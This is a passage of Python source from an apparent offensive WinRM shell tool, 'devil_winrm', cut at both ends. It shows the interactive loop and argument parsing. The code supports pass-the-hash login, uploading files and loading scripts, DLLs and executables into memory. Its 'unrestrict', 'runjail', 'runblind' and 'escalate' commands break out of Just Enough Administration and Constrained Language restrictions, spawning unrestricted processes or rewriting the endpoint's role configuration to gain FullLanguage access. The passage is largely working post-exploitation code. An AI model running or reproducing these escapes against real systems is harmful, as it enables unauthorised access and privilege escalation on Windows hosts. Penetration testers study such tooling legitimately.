               "operators, variables or subexpressions. Use runjail / unrestrict for those.")
        return
    cmdlet, args, params = parsed
    try:
        ps = PowerShell(r_pool)
        ps.add_cmdlet(cmdlet)
        for a in args:
            ps.add_argument(a)
        for name, value in params.items():
            ps.add_parameter(name, value)
        ps.invoke()
    except (WSManFaultError, WinRMTransportError) as e:
        ui.err(str(e))
        return
    host_text = _drain_host(r_pool)          # Write-Host / -WhatIf (host, not a stream)
    if host_text.strip():
        print(host_text.rstrip("\n"))
    rendered = format_ps_output(ps.output)   # objects -> client-side render
    if rendered:
        print(rendered)
    for error in ps.streams.error:
        ui.err(str(error._to_string))


def run_command_restricted(
    r_pool: RunspacePool, command: str, use_out_string: bool = True,
    language_mode: typing.Optional[str] = None,
) -> None:
    """
    Runs a command typed at the interactive prompt against a restricted/JEA
    session.

    In **NoLanguage** the raw text can't be sent at all (add_script is rejected), so
    a lone cmdlet is dispatched STRUCTURED via `_run_structured_command`. Otherwise,
    when `use_out_string` is True (chosen at connect time if Out-String is visible),
    the command is piped through the remote `Out-String -Stream` for native
    formatting; when False, the raw text is sent via add_script and rendered
    client-side by format_ps_output.
    """
    if language_mode == "NoLanguage":
        _run_structured_command(r_pool, command)
        return
    try:
        ps = PowerShell(r_pool)
        ps.add_script(command)
        if use_out_string:
            ps.add_cmdlet("Out-String").add_parameter("Stream")
        ps.begin_invoke()
        log.info("Executing command (restricted): {}".format(command))

        cursor = 0
        while ps.state == PSInvocationState.RUNNING:
            with DelayedKeyboardInterrupt():
                ps.poll_invoke()
            if use_out_string:
                # Out-String -Stream emits ready-to-print lines, so stream them
                # as they arrive.
                output = ps.output
                for line in output[cursor:]:
                    print(line)
                cursor = len(output)
        log.info("Command execution completed.")

        if not use_out_string:
            # Formatting a homogeneous result as an aligned table needs all rows
            # up front (to size the columns), so render once the pipeline is done.
            rendered = format_ps_output(ps.output)
            if rendered:
                print(rendered)

        host_text = _drain_host(r_pool)   # surface any Write-Host from the command
        if host_text.strip():
            print(host_text.rstrip("\n"))

        if ps.streams.error:
            for error in ps.streams.error:
                ui.err(error._to_string)
                log.error("Error: {}".format(error._to_string))
                log.error("\tCategoryInfo: {}".format(error.message))
                log.error("\tFullyQualifiedErrorId: {}".format(error.fq_error))
    except KeyboardInterrupt:
        if ps.state == PSInvocationState.RUNNING:
            log.info("Stopping command execution.")
            ps.stop()


def interactive_shell(
    r_pool: RunspacePool,
    is_restricted: bool = False,
    configuration_name: typing.Optional[str] = None,
    out_string_available: bool = True,
    language_mode: typing.Optional[str] = None,
) -> None:
    """Runs the interactive pseudo-shell."""
    log.info("Starting interactive PowerShell session...")
    unrestricted = False  # toggled by the 'unrestrict'/'jail' commands
    # How the current unrestrict is backed: None (off), "runspace" (a persistent
    # nested FullLanguage runspace via [runspacefactory]), or a jailbreak technique
    # name (each command runs in a fresh FullLanguage child -- works in
    # Constrained/NoLanguage where runspacefactory is blocked, but no state carries
    # between commands).
    unrestricted_via = None
    bypass_cache = {}  # lazily-computed compute_bypass_info() snapshot
    # If 'unrestrict -m conf' flips the endpoint to FullLanguage (via Set-PSSession-
    # Configuration), the original .pssc is stashed here and put back on exit.
    fullconf_restore = {}

    def _swap_pool(new_pool):
        """Reassign the live r_pool (escalate/unrestrict -m conf reconnect to a
        fresh pool) and close the one being replaced -- otherwise the superseded
        WinRS shell is leaked on the target for the rest of the process."""
        nonlocal r_pool
        old = r_pool
        r_pool = new_pool
        if old is not new_pool:
            try:
                old.close()
            except Exception:  # noqa: BLE001
                pass

    def bypass():
        """Endpoint bypass snapshot (visible cmdlets + technique picks), cached."""
        if "info" not in bypass_cache:
            bypass_cache["info"] = compute_bypass_info(r_pool, language_mode)
        return bypass_cache["info"]

    def _escalate_via_conf(csource=None, ctarget=None):
        """Escalate via the JEA-config rewrite (the 'conf' technique -- the last
        resort when NO spawn primitive is exposed at all, only a file-write
        cmdlet): run it, and on success SWAP to the fresh escapable pool, try the
        universal FullLanguage flip (the rewrite always exposes `externalcmd`, so
        it applies here too), and set the unrestrict state. Returns True if it
        escalated (fresh pool obtained), False otherwise (the routine has already
        reported why / shown the manual fallback). Called by explicit `unrestrict
        -m conf`, the no-arg unrestrict auto-fallback, and `escalate` itself as
        its own last resort."""
        nonlocal r_pool, unrestricted, unrestricted_via, language_mode
        tp = getattr(getattr(r_pool, "connection", None), "transport", None)
        new_pool = run_unrestrict_conf(
            r_pool, configuration_name, csource, ctarget,
            host=getattr(tp, "server", None), user=getattr(tp, "username", None),
            password=getattr(tp, "password", None))
        if new_pool is None:
            return False
        _swap_pool(new_pool)               # closures read r_pool live -> whole shell follows
        bypass_cache.clear()
        language_mode = detect_language_mode(r_pool)
        unrestricted = True

        # Upgrade to a REAL persistent runspace (state carries over, enables
        # upload/download/loadps/loaddll/runexe), restored on exit. Best-effort;
        # falls back to the per-command technique unrestrict. The rewrite always
        # exposes cmd/powershell as an external command, so 'externalcmd' carries
        # the flip -- same mechanism `escalate` uses for any other technique.
        if language_mode != "FullLanguage":
            shell = bypass().get("shell")
            full_pool = _flip_and_reconnect(r_pool, configuration_name, "externalcmd", shell=shell)
            if full_pool is not None:
                _swap_pool(full_pool)
                bypass_cache.clear()
                language_mode = "FullLanguage"
                fullconf_restore["cfg"] = configuration_name

        if language_mode == "FullLanguage" and ensure_unrestricted_runspace(r_pool):
            unrestricted_via = "runspace"
            ui.line("ok", "Unrestricted (FullLanguage persistent runspace) -- state carries "
                    "over, upload/download/loadps/… work. Use ", ("jail", "val.cmd"),
                    " to switch back.")
        else:
            unrestricted_via = bypass()["runjail"] or "externalcmd"
            ui.line("ok", "Unrestricted via ", (unrestricted_via, "val.cmd"),
                    " -- each command runs in a fresh full child. Use ",
                    ("jail", "val.cmd"), " to switch back.")
        return True

    def escalate():
        """LPE module: given an EXISTING unrestrict (however it was obtained --
        a per-command jailbreak technique, or the JEA-config rewrite as a last
        resort), flip the endpoint to FullLanguage for a REAL persistent
        runspace (state carries over; upload/download/loadps/loaddll/runexe
        start working). Requires `unrestrict` first: this is the LPE step, not
        the initial breakout -- it does NOT fall back to re-running `conf`
        (if that's what it took to get unrestricted, it already ran once; a
        failed flip means the flip itself didn't take, not that there's no
        spawn primitive). The flip runs in a spawned child entirely OUTSIDE the
        JEA proxy, regardless of what that role's VisibleCmdlets allows, so it
        works from Constrained/NoLanguage too. Returns True on success."""
        nonlocal r_pool, unrestricted, unrestricted_via, language_mode
        if not unrestricted:
            ui.warn("escalate needs an existing unrestrict -- run 'unrestrict' first "
                     "(it falls back to the JEA-config rewrite if nothing else works).")
            return False

        if language_mode == "FullLanguage":
            if ensure_unrestricted_runspace(r_pool):
                unrestricted_via = "runspace"
                ui.line("ok", "Persistent FullLanguage runspace ready -- state carries "
                        "over, upload/download/loadps/… work. Use ", ("jail", "val.cmd"),
                        " to switch back.")
                return True
            ui.err("Endpoint is FullLanguage but a persistent runspace didn't come up.")
            return False

        info = bypass()
        # Prefer whatever's already carrying us (consistent, no extra guessing);
        # fall back to the best auto-pick if that technique can't run blind.
        technique = unrestricted_via if unrestricted_via in _BLIND_CAPABLE_TECHNIQUES \
            else info["blind"]
        if not technique:
            ui.err("No spawn primitive available here to carry the FullLanguage flip.")
            return False
        shell = {"externalcmd": info.get("shell"),
                 "lolbin": info.get("lolbin")}.get(technique)
        ui.info(f"Escalating to FullLanguage via '{technique}'...")
        full_pool = _flip_and_reconnect(r_pool, configuration_name, technique, shell=shell)
        if full_pool is None:
            ui.warn(f"FullLanguage flip via '{technique}' didn't take -- staying on the "
                    "current per-command unrestrict.")
            ui.hint("The endpoint's role config may still have been rewritten on disk even "
                    "though the reconnect never confirmed FullLanguage (e.g. WinRM took "
                    "longer to restart than the retry budget) -- run 'jea-audit' or "
                    "reconnect to check, and re-run 'escalate' if it's now FullLanguage.")
            return False
        _swap_pool(full_pool)
        bypass_cache.clear()
        language_mode = "FullLanguage"
        fullconf_restore["cfg"] = configuration_name
        if ensure_unrestricted_runspace(r_pool):
            unrestricted_via = "runspace"
            ui.line("ok", "Escalated -- persistent FullLanguage runspace. Use ",
                    ("jail", "val.cmd"), " to switch back.")
        else:
            unrestricted_via = bypass()["runjail"] or technique
            ui.line("ok", "Endpoint is FullLanguage; using ",
                    (unrestricted_via, "val.cmd"), " for full access. Use ",
                    ("jail", "val.cmd"), " to switch back.")
        return True

    def _restore_on_exit():
        """Put the endpoint's original LanguageMode back if `escalate` flipped it
        to FullLanguage -- leaves the box as we found it. Runs on every shell exit.
        Also closes whichever RunspacePool is current (escalate/unrestrict -m conf
        may have swapped it one or more times since the session started -- main()
        only ever sees the original pool object, so it can't close this one)."""
        if fullconf_restore.get("cfg"):
            try:
                _restore_fulllanguage(r_pool, fullconf_restore["cfg"])
            except Exception:  # noqa: BLE001
                pass
            fullconf_restore.clear()
        try:
            r_pool.close()
        except Exception:  # noqa: BLE001
            pass

    # Set up history file
    if not HISTORY_FILE.exists():
        Path(HISTORY_FILE).touch()
    prompt_history = FileHistory(HISTORY_FILE)
    prompt_session = PromptSession(history=prompt_history)

    # Set up command completer. The lambda reads `unrestricted` at completion
    # time (not now), so Tab suggestions always reflect the current mode after
    # an unrestrict/jail toggle.
    completer = CommandPathCompleter(
        lambda: r_pool,
        get_mode=lambda: current_shell_mode(is_restricted, unrestricted, unrestricted_via),
        get_unrestricted_technique=lambda: unrestricted and unrestricted_via != "runspace",
    )

    # Set up key bindings
    kb = KeyBindings()

    @kb.add("enter", filter=has_completions)
    def _(event):
        """Accept the highlighted completion without executing the command."""
        event.current_buffer.apply_completion(
            event.current_buffer.complete_state.current_completion or Completion("", 0)
        )

    while True:
        try:
            try:
                prompt_text = ANSI(
                    get_prompt(r_pool, is_restricted, configuration_name,
                               unrestricted, unrestricted_via)
                )
            except (KeyboardInterrupt, EOFError):
                _restore_on_exit()
                return
            command = prompt_session.prompt(
                prompt_text,
                completer=completer,
                complete_while_typing=False,
                key_bindings=kb,
            )

            if not command:
                continue

            # Local command execution: a leading '!' runs the rest on the
            # operator's *own* machine. Handled before lower-casing so the local
            # command keeps its original case (e.g. !CAT vs !cat on POSIX).
            if command.lstrip().startswith("!"):
                run_local_command(command.lstrip()[1:])
                continue

            # Normalize command input
            command_lower = str(command).strip().lower()

            # Check for exit command
            if command_lower == "exit":
                log.info("Exiting interactive shell.")
                _restore_on_exit()
                return
            elif command_lower in ["clear", "cls"]:
                log.info("Clearing the screen.")
                clear()  # Clear the screen
                continue
            elif command_lower == "menu":
                log.info("Displaying menu.")
                info = bypass() if (is_restricted and not unrestricted) else None
                show_menu(is_restricted, unrestricted, info, unrestricted_via)
                continue
            elif command_lower == "jea-audit":
                log.info("Running JEA endpoint audit.")
                ui.info("Auditing endpoint (enumerating visible commands)...")
                report = audit_jea(r_pool, configuration_name)
                ui.jea_audit_report(report)
                continue
            elif command_lower == "jailbreak":
                # Advanced view: every jailbreak technique + whether it's usable
                # here, and the auto-picks runjail/runblind will use.
                info = bypass()
                ui.jailbreak_report(
                    info["language_mode"],
                    info["techniques"],  # already filtered (e.g. copyitem needs a writable target)
                    _JAILBREAK_TECHNIQUES,
                    info["runjail"],
                    info["blind"],
                )
                continue
            elif (
                is_restricted
                and not (unrestricted and unrestricted_via == "runspace")
                and command_lower.split(" ")[0] in _FULL_ONLY_COMMANDS
            ):
                # File-transfer / in-memory-exec helpers depend on the nested
                # unrestricted RUNSPACE (cmdlets / .NET reflection a JEA role
                # blocks). They work in a full session or after a runspace-backed
                # `unrestrict` -- NOT under a jailbreak-backed unrestrict (each
                # command is a fresh child with no shared runspace/state).
                cmd0 = command_lower.split(" ")[0]
                if unrestricted:
                    ui.warn(
                        f"'{cmd0}' needs a persistent runspace, which this "
                        f"'{unrestricted_via}'-backed unrestrict doesn't have "
                        "(each command is a fresh child). It only works after a "
                        "FullLanguage 'unrestrict' (or 'unrestrict -m runspace')."
                    )
                else:
                    ui.warn(
                        f"'{cmd0}' is not available in this JEA session. Run "
                        "'unrestrict' first (needs FullLanguage), or 'menu' to see "
                        "what's available."
                    )
                continue
            elif command_lower == "services":
                log.info("Displaying services.")
                get_services_command = (
                    "Get-ItemProperty 'Registry::HKLM\\System\\CurrentControlSet\\Services\\*' -ErrorAction "
                    "SilentlyContinue | Where-Object { $_.ImagePath -and ($_.ImagePath -notmatch 'system') } "
                    "| Select-Object @{n='Service';e={$_.PSChildName}}, @{n='Path';e={$_.ImagePath}}"
                )
                if unrestricted:
                    run_command_unrestricted(r_pool, get_services_command)
                    continue
                services, streams, had_errors = run_ps_cmd(r_pool, get_services_command)
                if not services:
                    ui.err("Can not retrieve service information")
                    continue
                print(services)
                continue

            elif command_lower.startswith("download"):
                command_parts = quoted_command_split(command)
                if len(command_parts) < 3:
                    ui.err(
                        "Usage: download <remote_path | pattern | dir> <local_path>"
                    )
                    continue
                # Handles a single file, a wildcard (*.jpg), or a whole directory.
                download_command(
                    r_pool,
                    unquote(command_parts[1]),
                    unquote(command_parts[2]),
                    unrestricted,
                )
                continue
            elif command_lower.startswith("upload"):
                command_parts = quoted_command_split(command)
                if len(command_parts) < 3:
                    ui.err(
                        "Usage: upload <local_path | pattern | dir> <remote_path>"
                    )
                    continue
                # Handles a single file, a wildcard (*.txt), or a whole directory.
                upload_command(
                    r_pool,
                    unquote(command_parts[1]),
                    unquote(command_parts[2]),
                    unrestricted,
                )
                continue
            elif command_lower.startswith("loadps"):
                command_parts = quoted_command_split(command)
                if len(command_parts) < 2:
                    ui.err("Usage: loadps <local_path>")
                    continue
                local_path = unquote(command_parts[1])
                local_path = Path(local_path).expanduser().resolve()

                if not local_path.exists():
                    ui.err(f"Local PowerShell script '{local_path}' does not exist.")
                    continue
                elif local_path.suffix.lower() != ".ps1":
                    ui.err(
                        "Please provide a valid PowerShell script file with .ps1 "
                        "extension."
                    )
                    continue

                load_ps(r_pool, local_path, unrestricted)
                continue
            elif command_lower.startswith("runps"):
                command_parts = quoted_command_split(command)
                if len(command_parts) < 2:
                    ui.err("Usage: runps <local_path>")
                    continue
                local_path = unquote(command_parts[1])
                local_path = Path(local_path).expanduser().resolve()

                if not local_path.exists():
                    ui.err(f"Local PowerShell script '{local_path}' does not exist.")
                    continue
                elif local_path.suffix.lower() != ".ps1":
                    ui.err(
                        "Please provide a valid PowerShell script file with .ps1 "
                        "extension."
                    )
                    continue

                run_ps(r_pool, local_path, unrestricted)
                continue
            elif command_lower.startswith("loaddll"):
                command_parts = quoted_command_split(command)
                if len(command_parts) < 2:
                    ui.err("Usage: loaddll <local_path>")
                    continue
                local_path = unquote(command_parts[1])
                local_path = Path(local_path).expanduser().resolve()

                if not local_path.exists():
                    ui.err(f"Local dll '{local_path}' does not exist.")
                    continue
                elif local_path.suffix.lower() != ".dll":
                    ui.err("Please provide a valid dll file with .dll extension.")
                    continue
                load_dll(r_pool, local_path, unrestricted)
                continue
            elif command_lower.startswith("runexe"):
                command_parts = quoted_command_split(command)
                if len(command_parts) < 2:
                    ui.err("Usage: runexe <local_path> [args]")
                    continue
                local_path = unquote(command_parts[1])
                local_path = Path(local_path).expanduser().resolve()

                if not local_path.exists():
                    ui.err(f"Local executable '{local_path}' does not exist.")
                    continue
                elif local_path.suffix.lower() != ".exe":
                    ui.err("Please provide a valid executable file with .exe extension.")
                    continue

                args = " ".join(command_parts[2:]) if len(command_parts) > 2 else ""

                run_exe(r_pool, local_path, args, unrestricted)
                continue
            elif command_lower.startswith("runjail"):
                method, remote_cmd = _extract_method(quoted_command_split(command)[1:])
                if not remote_cmd:
                    ui.err("Usage: runjail [-m <method>] <command> [args]")
                    continue
                width = max(80, shutil.get_terminal_size((120, 30)).columns)
                info = bypass()
                if method:  # advanced: caller forced a technique
                    t = _TECHNIQUE_BY_NAME.get(method)
                    if t is None:
                        ui.err(f"Unknown method '{method}'. Run 'jailbreak' to list.")
                        continue
                    if not t["captures"]:
                        ui.err(f"'{method}' can't capture output; use runblind.")
                        continue
                    if not _technique_available(t, info["language_mode"],
                                                info["visible"], info.get("applications", frozenset())):
                        ui.warn(f"'{method}' may not be usable here -- trying anyway.")
                    technique = method
                else:
                    technique = info["runjail"]
                if technique is None:
                    ui.err(
                        "No capturing runjail bypass here. Try 'runblind <command>' "
                        "(fire-and-forget) or 'jailbreak'/'jea-audit' to see options."
                    )
                    continue
                target = {"externalcmd": info.get("shell"),
                          "lolbin": info.get("lolbin"),
                          "copyitem": info.get("copyitem")}.get(technique)
                run_jailbreak_technique(r_pool, technique, remote_cmd, width, shell=target)
                continue
            elif command_lower.startswith("runblind"):
                method, remote_cmd = _extract_method(quoted_command_split(command)[1:])
                if not remote_cmd:
                    ui.err("Usage: runblind [-m <method>] <command> [args]  (no capture)")
                    continue
                info = bypass()
                primitive = method or info["blind"]
                if primitive is None:
                    ui.err(
                        "No blind spawn primitive visible (WMI / CIM / Start-Process / "
                        "New-Service / ScheduledTask / external shell). Run 'jailbreak' "
                        "or 'jea-audit' to see what's exposed."
                    )
                    continue
                if primitive not in _BLIND_CAPABLE_TECHNIQUES:
                    ui.err(f"'{primitive}' is not a blind spawn primitive.")
                    continue
                b_target = {"externalcmd": info.get("shell"),
                            "lolbin": info.get("lolbin")}.get(primitive)
                run_blind(r_pool, remote_cmd, primitive, shell=b_target)
                continue
            elif command_lower.split(" ")[0] == "unrestrict":
                forced, rest = _extract_method(quoted_command_split(command)[1:])
                info = bypass()
                # An explicit `-m conf` is always allowed through, even when already
                # unrestricted: it's the one technique that UPGRADES a per-command
                # bypass into a persistent FullLanguage runspace, so it must stay
                # reachable instead of being swallowed by the "already unrestricted" guard.
                if unrestricted and not (forced == "conf" and unrestricted_via != "runspace"):
                    if unrestricted_via != "runspace":
                        ui.warn(f"Already unrestricted (via {unrestricted_via}). "
                                "'escalate' can upgrade this to a persistent "
                                "FullLanguage runspace.")
                    else:
                        ui.warn("Already unrestricted.")
                    continue
                # `unrestrict [-m <technique>]`: any capturing jailbreak technique can
                # back a (per-command) unrestrict; `-m runspace` forces the persistent
                # nested runspace; `-m conf` ESCALATES via the JEA role config to a
                # persistent FullLanguage runspace (works even with no spawn primitive
                # at all). No -m = auto (runspace under FullLanguage, else the best
                # jailbreak technique).
                if forced == "conf":
                    # Rewrite the endpoint's JEA config + reconnect. Args: 0 = full auto;
                    # 1 = <target.psrc> (share still auto); 2 = <source.psrc> <target.psrc>.
                    cargs = quoted_command_split(rest) if rest else []
                    if len(cargs) >= 2:
                        csource, ctarget = unquote(cargs[0]), unquote(cargs[1])
                    elif len(cargs) == 1:
                        csource, ctarget = None, unquote(cargs[0])
                    else:
                        csource = ctarget = None
                    _escalate_via_conf(csource, ctarget)  # reports its own failure / manual hint
                    continue
                if forced == "runspace" or (forced is None):
                    ui.info("Attempting to break out into an unrestricted runspace...")
                    if ensure_unrestricted_runspace(r_pool):
                        unrestricted = True
                        unrestricted_via = "runspace"
                        ui.line("ok", "Unrestricted (persistent runspace). Every command "
                                "now runs with full cmdlet access, state carries over. Use ",
                                ("jail", "val.cmd"), " to switch back.")
                        log.info("Broke out into an unrestricted runspace.")
                        continue
                    if forced == "runspace":
                        ui.err("A persistent runspace needs FullLanguage. Try "
                               "'unrestrict -m <technique>' (see 'jailbreak').")
                        continue
                    forced = info["runjail"]  # auto-fallback to the best technique
                else:
                    t = _TECHNIQUE_BY_NAME.get(forced)
                    if t is None or not t.get("captures"):
                        ui.err(f"'{forced}' is not a capturing technique. Run 'jailbreak'.")
                        continue
                    if not _technique_available(t, info["language_mode"], info["visible"],
                                                info.get("applications", frozenset())):
                        ui.warn(f"'{forced}' may not be usable here -- trying anyway.")
                if forced:
                    unrestricted = True
                    unrestricted_via = forced
                    ui.line("ok", "Unrestricted via ", (forced, "val.cmd"),
                            " -- each command runs in a fresh FullLanguage child (full "
                            "access, but no state carries between commands). Use ",
                            ("jail", "val.cmd"), " to switch back.")
                    log.info("Unrestrict via jailbreak technique '%s'.", forced)
                elif _FILE_WRITE_CMDS & info.get("visible", set()):
                    # Last resort: no spawn primitive, but a write cmdlet is exposed ->
                    # rewrite the JEA role config and reconnect (unrestrict -m conf).
                    ui.info("No spawn primitive -- escalating via the JEA role config...")
                    if not _escalate_via_conf():
                        ui.line("info", "Run ", ("jea-audit", "val.cmd"),
                                " to see what's exposed.")
                else:
                    ui.err("Could not break out: no persistent runspace (needs "
                           "FullLanguage) and no usable runjail technique here.")
                    ui.line("info", "Run ", ("jea-audit", "val.cmd"), " / ",
                            ("jailbreak", "val.cmd"), " to see what's exposed.")
                continue
            elif command_lower == "escalate":
                escalate()
                continue
            elif command_lower == "jail":
                if not unrestricted:
                    ui.warn("Already in the restricted runspace.")
                    continue
                unrestricted = False
                unrestricted_via = None
                if fullconf_restore.get("cfg"):
                    # The live connection was opened while the endpoint's own
                    # config was temporarily flipped to FullLanguage (escalate /
                    # unrestrict -m conf) -- a JEA role is only read at session
                    # creation, so just clearing the local flags would leave
                    # every command still running against that same, still
                    # fully-open connection while claiming to be restricted.
                    # Put the LanguageMode back and reconnect for a genuinely
                    # restricted session.
                    try:
                        _restore_fulllanguage(r_pool, fullconf_restore["cfg"])
                    except Exception:  # noqa: BLE001
                        pass
                    fullconf_restore.clear()
                    fresh = _open_fresh_pool(r_pool, configuration_name, tries=6, delay=2.5)
                    if fresh is not None:
                        _swap_pool(fresh)
                        language_mode = detect_language_mode(r_pool)
                        bypass_cache.clear()
                        ui.line("ok", "Back in the ", ("JEA-restricted", "val.cfg"),
                                " runspace (endpoint config restored, reconnected).")
                    else:
                        ui.warn("Restored the endpoint's config, but couldn't reconnect -- "
                                "the current connection still has full access from the "
                                "earlier escalation.")
                    continue
                ui.line(
                    "ok", "Back in the ", ("JEA-restricted", "val.cfg"), " runspace."
                )
                continue
            elif is_restricted or unrestricted:
                if unrestricted and unrestricted_via == "runspace":
                    run_command_unrestricted(r_pool, command)
                elif unrestricted:
                    # jailbreak-backed unrestrict: run the command via the technique
                    # (a fresh FullLanguage child), reusing the same auto-picked target.
                    width = max(80, shutil.get_terminal_size((120, 30)).columns)
                    info = bypass()
                    target = {"externalcmd": info.get("shell"),
                              "lolbin": info.get("lolbin"),
                              "copyitem": info.get("copyitem")}.get(unrestricted_via)
                    run_jailbreak_technique(r_pool, unrestricted_via, command, width,
                                            shell=target)
                else:
                    run_command_restricted(r_pool, command, out_string_available,
                                           language_mode=language_mode)
                continue
            else:
                try:
                    ps = PowerShell(r_pool)
                    ps.add_script(command)
                    ps.add_cmdlet("Out-String").add_parameter("Stream")
                    ps.begin_invoke()
                    log.info("Executing command: {}".format(command))

                    cursor = 0
                    while ps.state == PSInvocationState.RUNNING:
                        with DelayedKeyboardInterrupt():
                            ps.poll_invoke()
                        output = ps.output
                        for line in output[cursor:]:
                            print(line)
                        cursor = len(output)
                    log.info("Command execution completed.")
                    log.info("Output: {}".format("\n".join(output)))

                    if ps.streams.error:
                        for error in ps.streams.error:
                            ui.err(error._to_string)
                            log.error("Error: {}".format(error._to_string))
                            log.error("\tCategoryInfo: {}".format(error.message))
                            log.error(
                                "\tFullyQualifiedErrorId: {}".format(error.fq_error)
                            )
                except KeyboardInterrupt:
                    if ps.state == PSInvocationState.RUNNING:
                        log.info("Stopping command execution.")
                        ps.stop()
        except KeyboardInterrupt:
            print("\nCaught Ctrl+C. Type 'exit' or press Ctrl+D to exit.")
            continue  # Allow user to continue or type exit
        except EOFError:
            _restore_on_exit()
            return  # Exit on Ctrl+D
        except (WSManFaultError, WinRMTransportError, AuthenticationError) as e:
            # The underlying WinRM/PSRP connection itself died (server restart,
            # auth context expiry, network drop) -- unlike a per-command failure,
            # every subsequent command would hit this same dead connection, so
            # don't claim the session is still alive. Fail fast like the top-
            # level connection errors in main() do.
            log.error("Connection lost: %s", e, exc_info=True)
            ui.err("Connection lost: {}".format(e))
            _restore_on_exit()
            return
        except Exception as e:
            # Never let a single command/technique failure kill the shell:
            # report it and drop back to the prompt so the operator can try
            # another command, another bypass method, etc.
            log.error("Unhandled command error: %s", e, exc_info=True)
            ui.err("Command failed: {}".format(e))
            ui.hint("Session still alive — try another command or a different -m method.")
            continue


# --- Main Function ---
def main():
    global RESET, RED, GREEN, YELLOW, BLUE, MAGENTA, CYAN, BOLD
    # Banner is printed after argument parsing (see below) so it can honour
    # --no-colors and doesn't precede --help/--version/usage errors.
    parser = argparse.ArgumentParser(
        prog=__toolname__,
        epilog="{} ({}) — see the README and docs/usage.md for the full guide.".format(
            __toolname__, __edition__
        ),
        formatter_class=argparse.RawTextHelpFormatter,
    )

    parser.add_argument(
        "-i",
        "--ip",
        required=True,
        help="remote host IP or hostname",
    )
    parser.add_argument("-u", "--user", help="username")
    parser.add_argument("-p", "--password", help="password")
    parser.add_argument("-H", "--hash", help="nthash")
    parser.add_argument(
        "--priv-key-pem",
        help="local path to private key PEM file",
    )
    parser.add_argument(
        "--cert-pem",
        help="local path to certificate PEM file",
    )
    parser.add_argument("--uri", default="wsman", help="wsman URI (default: /wsman)")
    parser.add_argument(
        "--ua",
        default="Microsoft WinRM Client",
        help='user agent for the WinRM client (default: "Microsoft WinRM Client")',
    )
    parser.add_argument(
        "--port",
        type=int,
        default=None,
        help="remote host port (default: 5985, or 5986 with --ssl)",
    )
    parser.add_argument(
        "-N",
        "--configuration-name",
        help="PSRP configuration name (endpoint) to connect to, e.g. a JEA "
        "endpoint (default: Microsoft.PowerShell)",
    )
    if is_kerb_available:
        parser.add_argument(
            "--spn-prefix",
            help="specify spn prefix",
        )
        parser.add_argument(
            "--spn-hostname",
            help="specify spn hostname",
        )
        parser.add_argument(
            "-k", "--kerberos", action="store_true", help="use kerberos authentication"
        )
    parser.add_argument(
        "--no-pass", action="store_true", help="do not prompt for password"
    )
    parser.add_argument("--ssl", action="store_true", help="use ssl")
    parser.add_argument("--log", action="store_true", help="log session to file")
    parser.add_argument("--debug", action="store_true", help="enable debug logging")
    parser.add_argument("--no-colors", action="store_true", help="disable colors")
    parser.add_argument(
        "--version",
        action="version",
        version="{} ({}) v{} (core {})".format(
            __toolname__, __edition__, __edition_version__, __version__
        ),
        help="show version",
    )

    args = parser.parse_args()

    # Set Default values
    auth = "ntlm"  # this can be 'negotiate'
    encryption = "auto"
    username = args.user

    # --- Run checks on provided arguments ---
    if args.no_colors:
        RESET = RED = GREEN = YELLOW = BLUE = MAGENTA = CYAN = BOLD = ""
    ui.init_console(no_colors=args.no_colors)
    ui.banner(__edition__, __edition_version__, __author_handle__)

    if args.cert_pem or args.priv_key_pem:
        auth = "certificate"
        encryption = "never"
        args.ssl = True
        args.no_pass = True
        if not args.cert_pem or not args.priv_key_pem:
            ui.err(
                "Both cert.pem and priv-key.pem must be provided for certificate "
                "authentication."
            )
            sys.exit(1)

    if args.hash and args.password:
        ui.err("You cannot use both password and hash.")
        sys.exit(1)

    if args.hash:
        ntlm_hash_pattern = r"^[0-9a-fA-F]{32}$"
        if re.match(ntlm_hash_pattern, args.hash):
            args.password = "00000000000000000000000000000000:{}".format(args.hash)
        else:
            ui.err("Invalid NTLM hash format.")
            sys.exit(1)

    if args.uri:
        if args.uri.startswith("/"):
            args.uri = args.uri.lstrip("/")

    # Resolve the port only now: None means "not specified", so an explicit
    # --port (even 5985) is always honoured, and only the unset default flips to
    # 5986 under --ssl.
    if args.port is None:
        args.port = 5986 if args.ssl else 5985

    if args.log or args.debug:
        level = logging.INFO
        # Disable all loggers except the root logger
        if args.debug:
            ui.info("Debug logging enabled.")
            level = logging.DEBUG
            os.environ["KRB5_TRACE"] = str(LOG_PATH)  # Enable Kerberos trace logging
        else:
            # Disable all loggers except the root logger
            for name in logging.root.manager.loggerDict:
                if not name.startswith("devil_winrm"):
                    logging.getLogger(name).disabled = True
        # Set up logging to a file
        try:
            logging.basicConfig(
                level=level,
                format="%(asctime)s - %(levelname)s - %(name)s - %(message)s",
                filename=LOG_PATH,
            )
            ui.info("Logging session to {}".format(LOG_PATH))
        except PermissionError:
            ui.err(
                "Permission denied to write to log file '{}'. Please check the "
                "permissions or run with elevated privileges.".format(LOG_PATH)
            )
            log.disabled = True
    else:
        log.disabled = True

    # --- Initialize WinRM Session ---
    log.info(
        "--- {} ({}) v{} started ---".format(
            __toolname__, __edition__, __edition_version__
        )
    )
    try:
        if is_kerb_available:
            if args.kerberos:
                auth = "kerberos"
                args.spn_prefix = (
                    args.spn_prefix or "http"
                )  # can also be cifs, ldap, HOST
                if not args.user:
                    try:
                        cred = GSSAPICredentials(RawCreds())
                        username = cred.name
                    except MissingCredentialsError:
                        ui.note(
                            "No credentials cache found for Kerberos authentication."
                        )
                        sys.exit(1)
                    except ExpiredCredentialsError as ece:
                        ui.err("The Kerberos credentials have expired.")
                        log.error("Expired credentials error: {}".format(ece))
                        sys.exit(1)
                # User needs to set environment variables `KRB5CCNAME` and `KRB5_CONFIG` as per requirements
                # example: export KRB5CCNAME=/tmp/krb5cc_1000
                # example: export KRB5_CONFIG=/etc/krb5.conf
            elif args.spn_prefix or args.spn_hostname:
                args.spn_prefix = args.spn_hostname = None  # Reset to None
                ui.note("SPN prefix/hostname is only used with Kerberos authentication.")
        else:
            args.spn_prefix = args.spn_hostname = None

        if args.no_pass and not args.hash:
            args.password = None
        elif args.user and not args.password:
            args.password = prompt("Password: ", is_password=True)
            if not args.password:
                args.password = None

        if username:
            log.info(
                "[*] Connecting to '{}:{}' as '{}' ({})"
                "".format(args.ip, args.port, username, auth)
            )
            ui.line(
                "info",
                "Connecting to ",
                ui.val(f"{args.ip}:{args.port}", "val.host"),
                " as ",
                ui.val(username, "val.user"),
                " ...",
            )
        else:
            log.info("[*] Connecting to '{}:{}'".format(args.ip, args.port))
            ui.line(
                "info",
                "Connecting to ",
                ui.val(f"{args.ip}:{args.port}", "val.host"),
                " ...",
            )

        with WSManDW(
            server=args.ip,
            port=args.port,
